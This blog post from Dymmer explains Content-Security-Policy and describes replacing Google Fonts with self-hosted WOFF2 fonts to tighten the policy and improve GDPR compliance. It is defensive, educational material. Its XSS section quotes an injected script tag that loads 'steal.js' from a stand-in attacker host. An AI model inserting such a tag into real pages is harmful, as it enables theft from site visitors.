id: content-security-policy-and-self-hosted-woff2-fonts
title: Content-Security-Policy (CSP): What It Is, What Attacks It Stops, and Why We Replaced Google Fonts with Local WOFF2
subtitle: How the browser's security allowlist works, how to roll it out without breaking production, and our practical migration to self-hosted Inter and JetBrains Mono in Dymmer.
date: 2026-12-23
author: manuel
category: Web & Security
tags: Security, CSP, Privacy, GDPR, Fonts, WOFF2, HTTP, Dymmer
language: en
alternate: content-security-policy-y-fuentes-autoalojadas-woff2
summary: Practical guide to Content-Security-Policy (CSP): what it is, how it defends against XSS, data exfiltration, and third-party leaks, how browsers enforce it, and how Dymmer tightened its CSP and GDPR posture by replacing Google Fonts with self-hosted variable WOFF2 fonts.

When you open a modern web page, your browser doesn't just download an HTML document: it fetches stylesheets, fonts, images, scripts, WebSocket connections, and often assets scattered across half a dozen third-party domains. By default, browsers trust whatever the HTML points to.

The risk is straightforward: if an attacker manages to inject a malicious tag into your page — or if a third-party dependency gets compromised — the browser will run that code with the exact same privileges as your own application.

**`Content-Security-Policy` (CSP)** was designed to replace that blind trust with explicit rules. In this guide we explain what CSP is, why it exists, which real-world attacks it mitigates, how browsers evaluate it, and how we put it into practice at **Dymmer** by dropping Google Fonts in favor of self-hosted **Inter** and **JetBrains Mono** variable `woff2` files.

---

## 1. What Is Content-Security-Policy (CSP)?

**`Content-Security-Policy`** is an HTTP response header sent by your web server alongside the HTML document. It gives the browser a **strict allowlist** specifying which types of resources may be loaded or executed, and from which exact origins.

Instead of trying to maintain a blocklist of bad actors, you declare what is legitimate. **Anything not listed in the policy is blocked automatically by the browser** before it executes or even hits the network.

A minimal CSP header looks like this:

```http
HTTP/2 200 OK
content-type: text/html; charset=utf-8
content-security-policy: default-src 'self'; font-src 'self' data:; img-src 'self' data:; object-src 'none'; frame-ancestors 'none';
```

---

## 2. Why It Was Built and What Attacks It Prevents

The Web's baseline *Same-Origin Policy* (SOP) isolates tabs from each other, but **it does not stop a page from loading and executing resources from arbitrary external origins** once referenced in the DOM. CSP closes that gap and serves as a defense-in-depth barrier against four major threats:

1. **XSS (*Cross-Site Scripting*):** even if a bug lets an attacker inject `<script src="https://attacker.example/steal.js"></script>` or malicious code into a victim's page, a strict CSP stops the browser from fetching or executing that script.
2. **Silent data exfiltration (*Magecart* / web skimmers):** even if unwanted code somehow executes on a login or checkout screen, locking down `connect-src` and `form-action` prevents it from shipping credentials or payment fields off to an attacker's endpoint.
3. **Clickjacking and UI redressing:** setting `frame-ancestors 'none'` (or `'self'`) stops malicious sites from embedding your dashboard inside an invisible `<iframe>` to trick users into clicking sensitive actions.
4. **Privacy leaks and supply-chain exposure:** every third-party host allowed in your CSP is an external party that receives every visitor's IP address, `User-Agent`, and browsing context — and whose compromise directly threatens your application.

---

## 3. How CSP Works Inside the Browser

CSP enforcement happens inside the **visitor's browser** every time it parses or requests an asset:

```mermaid
sequenceDiagram
    autonumber
    actor Browser as User's Browser
    participant Server as Your Web Server (Dymmer)
    participant ThirdParty as Unlisted External Origin

    Browser->>Server: GET /dashboard
    Server-->>Browser: 200 OK + Content-Security-Policy header
    Note over Browser: Stores the allowlist of permitted origins
    Browser->>Server: GET /fonts/inter-latin.woff2 ('self')
    Server-->>Browser: 200 OK (font allowed and rendered)
    Note over Browser: Encounters a resource pointing outside the allowlist
    Browser--xThirdParty: Request blocked by CSP before execution
    Note over Browser: Logs violation in DevTools console or CSP report
```

### Core CSP Directives

| Directive | What It Governs | Typical Recommended Value |
| --- | --- | --- |
| **`default-src`** | Fallback rule for any resource type without its own directive | `'self'` |
| **`script-src`** | Where JavaScript may be downloaded and executed from | `'self'` (ideally with nonces or hashes instead of `'unsafe-inline'`) |
| **`style-src`** | Allowed origins for CSS stylesheets | `'self'` (plus only strictly required origins) |
| **`font-src`** | Where font files (`woff2`, etc.) may be loaded from | `'self' data:` |
| **`img-src`** | Valid origins for images and icons | `'self' blob: data:` |
| **`connect-src`** | Allowed targets for `fetch`, `XMLHttpRequest`, and WebSockets (`wss://`) | `'self'` and your own endpoints |
| **`frame-src`** | External origins allowed inside `<iframe>` elements on your site | `'self'` (or `'none'` if you embed nothing external) |
| **`frame-ancestors`** | Which external sites may embed your page in an `<iframe>` | `'none'` or `'self'` |

> **Rolling it out without breaking production:** before enforcing `Content-Security-Policy`, deploy it first as **`Content-Security-Policy-Report-Only`**. The browser evaluates every rule in audit mode and logs violations in the console (or posts them to your reporting endpoint) without blocking any live users, letting you refine the policy safely.

---

## 4. Real-World Example in Dymmer: Replacing Google Fonts with Local `woff2`

For years, almost every web app dropped the standard Google Fonts snippet into its `<head>`:

```html
<link rel="preconnect" href="https://fonts.googleapis.com" />
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin />
<link
  rel="stylesheet"
  href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=JetBrains+Mono:wght@400;500&display=swap"
/>
```

That ubiquitous pattern carries **three real costs** that clash with how we build Dymmer:

1. **Wider CSP surface:** it forces you to open `style-src` to `https://fonts.googleapis.com` and `font-src` to `https://fonts.gstatic.com`.
2. **European privacy & GDPR:** every page view connects directly to Google's servers, transmitting the visitor's IP address without prior consent — a practice already ruled unlawful by European courts (notably the 2022 Munich Regional Court ruling).
3. **The outdated shared-cache myth:** for a long time, external CDNs were justified on the assumption that visitors "already had the font cached from another site." All modern browsers now enforce **HTTP cache partitioning** by top-level site, meaning every domain fetches its own copy anyway. An external CDN saves zero bytes while adding two extra DNS lookups and TLS handshakes.

### What We Did Instead

We bundled variable **`woff2`** subsets (high native compression supported across all modern browsers) for both of our typefaces — **Inter** and **JetBrains Mono** — split by Unicode range (`latin` and `latin-ext`):

* `inter-latin.woff2` (~48 KB) and `inter-latin-ext.woff2` (~85 KB)
* `jetbrains-mono-latin.woff2` (~31 KB) and `jetbrains-mono-latin-ext.woff2` (~11 KB)

Thanks to `unicode-range`, a browser rendering English or Spanish text **only downloads the `latin` file** (~48 KB covering weights `100` through `900` in a single variable font) over the existing HTTP/2 or HTTP/3 connection already open to `dymmer.com`:

```css
@font-face {
  font-family: "Inter";
  font-style: normal;
  font-weight: 100 900;
  font-display: swap;
  src: url("/fonts/inter-latin.woff2") format("woff2");
  unicode-range: U+0000-00FF, U+0131, U+0152-0153, U+02BB-02BC, U+02C6, U+02DA,
    U+02DC, U+0304, U+0308, U+0329, U+2000-206F, U+20AC, U+2122, U+2191,
    U+2193, U+2212, U+2215, U+FEFF, U+FFFD;
}

@font-face {
  font-family: "JetBrains Mono";
  font-style: normal;
  font-weight: 100 800;
  font-display: swap;
  src: url("/fonts/jetbrains-mono-latin.woff2") format("woff2");
  unicode-range: U+0000-00FF, U+0131, U+0152-0153, U+02BB-02BC, U+02C6, U+02DA,
    U+02DC, U+0304, U+0308, U+0329, U+2000-206F, U+20AC, U+2122, U+2191,
    U+2193, U+2212, U+2215, U+FEFF, U+FFFD;
}
```

### Before and After in Our CSP Header

Once the external `<link>` tags disappeared from our root layout, our CSP dropped both Google origins and locked fonts strictly to our own origin:

```diff
- style-src 'self' 'unsafe-inline' https://hcaptcha.com https://*.hcaptcha.com https://fonts.googleapis.com;
- font-src 'self' data: https://fonts.gstatic.com;
+ style-src 'self' 'unsafe-inline' https://hcaptcha.com https://*.hcaptcha.com;
+ font-src 'self' data:;
```

The result: **zero outbound font requests**, faster first paint, cleaner GDPR compliance, and a tighter, easier-to-audit security policy.

---

## 5. Auditing Your Own Site's CSP in One Minute

You can check what policy your server currently sends with a single `curl` command:

```bash
curl -sI https://your-domain.tld | grep -i content-security-policy
```

If nothing comes back, your app doesn't send a CSP header yet. To adopt one safely:

1. Open your browser DevTools **Network** tab and list every third-party host your site contacts on load.
2. Ask which ones are truly necessary (can you self-host your `woff2` fonts, icons, or static scripts?).
3. Ship an initial policy using `Content-Security-Policy-Report-Only`, exercise your critical user flows, and inspect the browser console for unintended blocks.
4. Once the console is clean, switch the header to an enforced `Content-Security-Policy`.

Hardening web security rarely requires adding heavy new layers — most of the time, it comes from **removing unnecessary third-party dependencies**. Self-hosting `woff2` fonts and tightening your CSP is a 30-minute change that improves security, privacy, and speed all at once.
